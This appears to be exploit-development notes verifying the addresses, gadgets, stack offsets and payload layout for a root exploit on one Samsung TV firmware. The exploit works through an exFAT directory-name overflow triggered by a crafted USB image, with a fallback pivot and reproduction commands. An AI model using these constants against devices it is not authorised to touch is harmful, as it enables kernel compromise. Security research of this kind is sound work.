# Verified constants — QN65Q70TAFXZC, T-NKMAKUC-2743.0

Offline analysis of artifacts recovered **from this TV** by this TV. Rewritten
2026-12-16 (second session). **The first session's version of this file was
wrong**: its "+0x40 erratum", its cave address and its retraction of the ROP
chain all came from one address-mapping mistake, and are withdrawn (§5). The
original is in git (`07a6245`).

| Artifact | SHA-256 |
|---|---|
| `uImage` (decrypted kernel), 7,041,280 B | `72b2673e1e7b200cd3640a929e52609548e6e2e36e6d09923589d9cc6cf56453` |
| `exfat_core.ko`, 65,198 B | `9905f0dd05deac7431b4e004288e9960ad6150a1f0959ea0506cc20ccc763d48` |
| `exfat_fs.ko`, 29,566 B (pulled from the TV 2026-12-16) | `ecba9abb41246e94310c1f4cefb887e54a3c7f554220e747b71715a0fb6cff42` |

Method: TEE decrypt via `tools/tee-client`, then `selfcheck.py`, which asserts
everything below against raw bytes. The chain itself **ran on this TV on
2026-12-16 and gave root** (`ROOT-FXZC.md`).

---

## 0. How addresses map into the file — read this first

The artifact is a u-boot legacy image: a 64-byte header, then the kernel
`Image`. The Image's first byte is `stext`, linked at `0xc0008000`:

```
file offset = 0x40 + (VA - 0xc0008000)
```

Three independent facts pin it, plus a fourth that names the functions
(`mapping_test.py`):

1. The header's load and entry fields are both `0x80008000`, so the entry
   point is the first payload byte; `TEXT_OFFSET` is `0x8000`, so that byte is
   `0xc0008000`. (The first payload bytes are `stext`; the Hyp-mode trampoline
   is at offset `0x18`.)
2. The kernel stores 47,743 pointers into its own image (ops tables, literal
   pools). **16,140** land on a function's first instruction with the header
   stripped; **1,083** do if it is left in.
3. Every entry of the write-up's table decodes as documented at the address as
   written (§1).
4. The kernel's export table is in the image as `{value, name}` records
   (8,842 of them, `kernelimage.exported_symbols`). For the four exported §4
   symbols it gives the write-up's addresses exactly — e.g. the record at
   `0xc0603a08` is `{0xc003b87c, "call_usermodehelper"}`. So **there is a symbol
   source**: `mapping_test.py <uImage> --symbol <name>`.

**Always go through `kernelimage.KernelImage`; never index the file by
address.** The first session read the file at `VA - 0xc0008000` while believing
it had applied the header shift. That reports every address 0x40 too high.

---

## 1. `USB-EXPLOIT.md` §4 — correct as written

| Symbol | VA | Verified at that VA |
|---|---|---|
| `call_usermodehelper` | `0xc003b87c` | `mov ip, sp ; push {r4,fp,ip,lr,pc}` — function entry |
| `memcpy` | `0xc020b120` | `push {r0,r4,lr}` ; `subs r2,r2,#4` ; `ands ip,r0,#3` |
| `v7_coherent_kern_range` | `0xc001d808` | `mrc p15,0,r3,c0,c0,1` (CTR) |
| `schedule_timeout_uninterruptible` | `0xc05330e0` | `mov ip, sp ; push {fp,ip,lr,pc}` — function entry |
| **`ldm ip,{r2,r3,r4,r7,r8,r9,sl,sp,lr,pc}`** | **`0xc05455bc`** | word `0xe89ce79c`, the only one in the image (§4) |
| copy window | `0xc010f424` | `mov r2,r4 ; mov r1,ip ; mov r0,r6 ; blx r3 ; … ; bne 0xc010f200` |
| copy-window epilogue | `0xc010f200` | `mov r0,r5 ; sub sp,fp,#0x28 ; ldm sp,{r4-r11,fp,sp,pc}` |
| post-copy `r1` saver | `0xc04b35d0` | `str r1,[r4,#0x18] ; sub sp,fp,#0x1c ; ldm sp,{r4-r7,fp,sp,pc}` |
| cache-flush wrapper | `0xc00128ec` | `add r1,r4,#0x1c ; mov r0,r4 ; bl 0xc001d808 ; …` |
| UEP verification gate | `0xc01de028` | function entry; its three identifying strings are in the image |
| cave | `0xc0008358..0xc0009000` | §2 |

---

## 2. The cave

```
zero 0xc0008358..0xc0009000   3240 bytes   <- the cave
0xc0009000                    mov ip, sp ; push {fp,ip,lr,pc}   <- live code resumes
```

`DEST = 0xc00083d8`, `SAVE_IP = 0xc0008d00`, `FAKE_SP = 0xc0008e00` and the
copy frame (`fp 0xc0008428 - 0x28 = 0xc0008400`) are all inside it and zero in
the image.

**Writing past `0xc0009000` corrupts live code.** The first session's figures
(`0xc0008398..0xc0009040`) are the same bytes labelled 0x40 high; a 3240-byte
copy placed by them would end 64 bytes into that function.

---

## 3. The primitive, read from the module bytes

`exfat_get_uni_name_from_ext_entry` @ module `0x1bc4`. It has **no direct
caller**: its only reference is `.data+0x94`, the filesystem function table,
loaded by `ffsReadDir` as `ldr r4, [ip, #0x1c] ; blx r4` (`0x2a38`).

```
0x1bfc  ldrb r5, [r0, #1]               ; secondary_count, FROM MEDIA, unvalidated
0x1c4c  mla  r5, r3(#0x1e), r5, r4      ; end = dest + 30*n
0x1c50  sub  r5, r5, #0x1e              ; end = dest + 30*(n-1)
0x1c6c  mov  r3, r4                     ; cursor = this element's slot start
0x1c70  add  r4, r4, #0x1e              ; slot end, 30 B on each element
0x1c78  ldrh r2, [r1, #2]!              ; UTF-16 unit from media
0x1c7c  cmp  r2, #0                     ; a NUL unit ends THIS element
0x1c80  strh r2, [r3], #2               ; unbounded store
0x1c88  cmp  r3, r4 ; bne               ; else run to the slot end
0x1c90  strh r8, [r4]                   ; NUL at the slot end
```

`num_ext = 67` gives 66 elements, **1980 bytes**, each element in its own
30-byte slot at `uniname + 30*i`. A NUL unit **is stored** and ends its
element (the units after it in that slot are never written); an element with
no NUL gets a NUL at the slot end, which the next element then overwrites.
Before each element the entry's type byte must be `0xC1` (`exfat_get_entry_type`
returns `0x202` for exactly that; anything else and the loop bails).
`num_ext >= 19` reaches the saved registers. **`num_ext = 70` boot-looped the
reference TV** — 67 is the field-validated value, not a range.

### Where the destination is, and what the frame looks like

The destination is **`ffsReadDir`'s own `uni_name`, at `fp - 0x230`** (the
`sub r3, fp, #0x230` at `0x2a14` is the argument). Not `count_dos_name_entries`.

```
0x2670  mov ip, sp ; push {r4,r5,r6,r7,r8,r9,sl,fp,ip,lr,pc} ; sub fp, ip, #4
0x26b0  sub sp, fp, #0x28
0x26b4  ldm sp, {r4,r5,r6,r7,r8,r9,sl,fp,sp,pc}
```

So, with `uniname = fp - 560`: saved `r4` at `fp-40` = `uniname+520`, …, saved
`fp` at `+548`, the `sp` field at `+552`, saved `pc` at `fp-4` = `+556`. That
is the write-up's `+520 … +556` table exactly.

### Live registers at the pop (success path `0x2be0..0x2c2c`)

| Register | Value |
|---|---|
| `r0` | 1 |
| `r1`, `r2`, `r3`, `lr` | driver state (`inode`, `dir`, `asr(count, log2)`, `log2`) |
| **`ip`** | **`r7 + 0x310`** (`add ip, r7, #0x310` at `0x2bf8`; no call before the epilogue) |
| `r4`–`sl`, `fp`, `sp` field, `pc` | attacker, from `uniname+520 … +556` |

`r7` is the `dir_entry_t` that `FsReadDir` passes through from
`exfat_iterate`, i.e. memory the overflow has covered. **1420 is derived from
this TV's own modules** (2026-12-16; `exfat_fs.ko` sha256 `ecba9abb…` is in
`backups/artifacts/`, and `selfcheck.py` asserts this):

```
exfat_iterate (exfat_fs.ko 0x2e4):
  push {r4-r11,fp,ip,lr,pc} ; sub fp, ip, #4 ; sub sp, sp, #0x36c
  ...
  sub r1, fp, #0x36c        ; de = fp-0x36c = sp+40 at the call
  bl FsReadDir
```

With `S` the stack pointer at that call: `FsReadDir` pushes 8 registers and
`ffsReadDir` 11 and sets `fp = S-36`, so `uniname = fp-560 = S-596`;
`de = S+40`; `ip = de+0x310 = S+824 = uniname+1420`.

(Background: upstream measured `fp+0x35c` under a kernel debugger in its lab,
on a different pair of modules. It did not need to transfer; it happens to.)

### How far the overflow reaches, and where the kernel stack ends

Same arithmetic, continued upward from `S`. `exfat_iterate`'s entry stack
pointer is `S+920`; above it are `iterate_dir` (56 bytes: 11 registers and
`sub sp, sp, #0xc`), the `getdents`/`getdents64` syscall (64 bytes: 8
registers and `sub sp, sp, #0x20`), and the 72-byte `pt_regs`. Kernel stacks
are 8 KB here (the syscalls mask `sp` with `~0x1fff` to find `thread_info`).
So the top of the scanning thread's kernel stack is at `S+1112`.

A 1980-byte overflow (`num_ext = 67`) ends at `uniname+1980 = S+1384`:
**272 bytes past the top of the stack**, in whatever memory the page
allocator put after it. Along the way it passes through `exfat_iterate`'s
saved registers, `iterate_dir`'s frame, the syscall's frame and its `pt_regs`
— all dead, because control never returns past `ffsReadDir`'s epilogue. The
272 bytes beyond are not the thread's own memory. `stack_margin.py` prints
this for every caller of `iterate_dir`; the two `getdents` syscalls are the
ones a user-space directory scan goes through. (Kernel-internal callers have
deeper frames: +112 and +208 bytes of margin on two of those paths.)

What is written there: the tail of the cave blob from `uniname+1708` on, i.e.
the end of the stage and 20 bytes of name pattern. What sits after the stack
is unknown and can differ per boot. The write-up's one run on the reference
TV survived it; the documented boot loop was at `num_ext = 70`, 362 bytes
past the top.

The validated stage also puts its `argv` array at `[SAVE_IP]-256+16 =
uniname+1720 … +1732`, which is beyond the stack top as well.

A stage that fits inside the stack has to end by `uniname+1708`: with the
builder's 152 bytes of frames ahead of the payload, the payload may be at
most 136 bytes, and with 30-byte slots `num_ext = 57` (1680 bytes) leaves
260 for the blob, 108 for the stage. Upstream's stage is 388.

### The success-path gate (what must be true for `ip` to be the payload)

`ip = r7 + 0x310` is set only on the path `0x2be0..0x2c2c`, which runs when the
file passes the driver's name check. On a mismatch the code goes back to
scanning (`b 0x2894`) and returns later with a meaningless `ip`, so the chain
cannot work. From the module:

* After the overflow, `nls_uniname_to_cstring(sb, de, uniname)`
  (`0x9018`) converts the name into `de.Name`: **at most 255 units**, or
  fewer if a NUL unit comes first (`r6 = uniname + 0x1fc` bounds the loop).
  Each unit becomes 1–6 bytes (`convert_uni_to_ch`: 1 for `<= 0x7f`, else the
  charset's `uni2char` with room for 6). The trigger's units are all
  `0x8000..0x80fe`, so with UTF-8 this writes 765 bytes: `uniname+636 …
  +1401`, ten bytes short of the `strd` region and nineteen short of the
  frame at 1420. **If `de` were 19 bytes higher, the gate's own conversion
  would destroy the frame.** That margin is another reason 1420 must be read
  from this TV's module.
* `nls_cstring_to_uniname(sb, uniname, de, &lossy)` (`0x90b4`) decodes the
  string back into `uni_name` (so `uniname+0 … +520`
  is rewritten after the overflow; harmless), applies the volume's up-case
  table (identity for these units), stops at **255** characters
  (`cmp r7, #0xff`), stores that count as `name_len` at `uniname+0x202`
  (`fp-0x2e`) and `calc_checksum_2byte` of the up-cased copy as `name_hash`
  at `uniname+0x200` (`fp-0x30`).
* The check at `0x2aac..0x2ac8`: the stream entry's `NameHash` (byte 4) must
  equal `name_hash` and its `NameLength` (byte 3) must equal `name_len`.
* `calc_checksum_2byte` (`0x2d90`): `lsr r3,r0,#1 ; orr r3,r3,r0,lsl #15 ;
  uxtah r3, byte, r3` — rotate right one, add byte — the same transform as
  the entry-set checksum.

So the trigger's stream entry must carry `name_len = 255` and
`name_hash = hash(first 255 units as stored)`, which is what upstream's
builder does, and `verify_trigger.py` recomputes from the image.

The other things the driver does **after** the overflow, before the pop:

* `strd r0, r1, [ip, #-8]` (`0x2c08`) rewrites `uniname+1412..1419`. Harmless
  to a frame at `[ip, ip+40)`; it would destroy the `lr`/`pc` of a
  decrement-before `ldm`.
* The two conversions above: `uniname+0 … +520` and `uniname+636 … +1401`.

Chain data must stay out of those regions; the builder keeps it at
`+1420…`, and the first frame's `r4` carries the one deliberate NUL unit
(its high half), so `r7`/`r8` after it in the same slot are never written.
Both are unused.

### Entry-set checksum (required)

`calc_checksum_1byte` @ `0x2d44`: rotate-right-1 then add byte. An entry set
without it is rejected before the vulnerable path. `exfatgen.py` implements it.

---

## 4. The gadget is real

`0xc05455bc` holds `0xe89ce79c` = `ldm ip, {r2,r3,r4,r7,r8,r9,sl,sp,lr,pc}`,
the only such word in the image.

It is a word inside a table of big-endian 16-bit code points (the entries
`0x9ce7`, `0x9ce8`). **That does not matter.** A gadget needs executable memory
at a 4-byte-aligned address decoding to the wanted instruction. It is, and it
does. "Is this inside a real function?" is a question about finding code, not
about whether an address is usable.

The frame is `[ip, ip+40)`, increment after: `r2` at `ip+0`, `r3` (=`memcpy`)
at `+4`, `r4` (copy length) at `+8`, `r7`,`r8` at `+12`,`+16`, `r9` at `+20`,
`sl` at `+24`, `sp` at `+28`, `lr` at `+32`, `pc` (copy window) at `+36`.

### The stage may pass `envp = NULL` on this kernel

Upstream's stage calls `call_usermodehelper(path, argv, NULL, 0)`. In mainline
with `CONFIG_COMPAT`, `do_execve`'s `count()` would treat a NULL `envp` as a
compat pointer and fault. This kernel's `count()` (`0xc0103b58`, reached from
`do_execveat_common` `0xc0103cd0` at `0xc0104184`) starts with
`subs r6, r0, #0 ; beq → return 0`: a NULL array is an empty environment and
the exec proceeds. (Path read from the image: `call_usermodehelper`
`0xc003b87c` → setup `0xc003b1d0` → work `0xc003b93c` → async `0xc003b9ac`
→ `do_execve` `0xc0104354`.)

---

## 5. Withdrawn: the first session's claims

| Claim (first session) | Why it is wrong |
|---|---|
| The §4 table is uniformly 0x40 too low ("+0x40 erratum") | Table is right. File read without stripping the header (§0) |
| Cave `0xc0008398..0xc0009040` | Same bytes, 0x40 high; overruns live code |
| The `ldm ip` gadget "does not exist"; `ip`, `DEST`, `FAKE_SP`, the chain are void | Gadget is at the documented address and decodes to the documented instruction (§4) |
| "31,228 LDM-from-`ip` encodings, nearly all ordinary epilogues" | They are `ldm sp` (31,250 with condition AL). `ldm ip`: 45, about what random data gives. The conclusion "no `ldm ip` in code" is right and irrelevant |
| "Every `bl` is `0xebfffffe`" | 95,645 `bl` with real targets; zero such words. True of the `.ko`, not the kernel |
| Destination "a caller stack buffer in `count_dos_name_entries`" | It is `ffsReadDir`'s `uni_name` (§3) |
| (in `FINDINGS-FXZC.md` 5.4) "No symbol source exists on this TV" | The export table is in the image: 8,842 `{value, name}` records (§0) |

Why the first session's tests passed while proving something else: "a frame
prologue occurs within 0x2000 bytes before" is true almost anywhere within
8 KB after any function, so it cannot tell 0x40 apart; and "the region has 0
function prologues / a low AL ratio" classifies a region as data, which says
nothing about one word. The old `selfcheck.py` encoded all of this and printed
ALL CHECKS PASS.

---

## 6. Fallback pivot (if the `ldm ip` chain fails on hardware)

`pivot_scan.py`. Not tested.

At the pop the attacker also holds a live pointer to the payload in `ip` and
`sl`. Boot-only code in `__mmap_switched` (0x6c8 bytes past the cave) is:

```
0xc00096c8  mov sp, ip ; ldr ip, [sl, #0x10] ; add ip, ip, sl ; mov pc, ip
```

With `sl` chosen, this sets `sp` to the payload and jumps to `A + [A] - 0x10`
for any readable kernel word `A`. Twelve such landings hit an `ldm sp, {..pc}`.
Eleven are real code, confirmed by disassembling each neighbourhood (ten are
APCS epilogues preceded by `sub sp, fp, #N`), e.g.

```
sl = 0xc0534888   [0xc0534898] = 0   ->  0xc0534888  ldmia sp!, {r4, pc}
sl = 0xc0346de4   [0xc0346df4] = 4   ->  0xc0346de8  ldm sp, {r4-r9,fp,sp,pc}
```

The twelfth, `0xc054c844` (`ldmia sp!, {r0,r1,r2,r3,…}`), looks ideal and sits
in a font table: the words around it are sparse code points with zero padding.
Do not use it without more evidence. Other transfers through `ip`: 52 `blx ip`,
`mov pc, ip` at `0xc00096d4` (same function). There is no `bx ip` and no
`ldr pc, [ip, …]`.

This only relocates the stack into the payload; calling a kernel function
still needs `r0–r3`.

---

## 7. Reproducing

```
python3 lab-exfat/selfcheck.py            # stdlib only; must print ALL CHECKS PASS
python3 lab-exfat/verify_trigger.py ../build/nikem-usb.img   # a built image; 72 checks
python3 lab-exfat/mapping_test.py backups/artifacts/uImage-2743.bin --symbol commit_creds
/tmp/venv-cs/bin/python lab-exfat/mapping_test.py backups/artifacts/uImage-2743.bin
/tmp/venv-cs/bin/python lab-exfat/pivot_scan.py  backups/artifacts/uImage-2743.bin
/tmp/venv-cs/bin/python lab-exfat/kdis.py backups/artifacts/uImage-2743.bin 0xc010f424 0xc010f448
/tmp/venv-cs/bin/python lab-exfat/komodule.py backups/artifacts/exfat_core.ko ffsReadDir --start 0x580 --count 8
```

Quote raw words from `KernelImage.word()`, never hex from a listing.
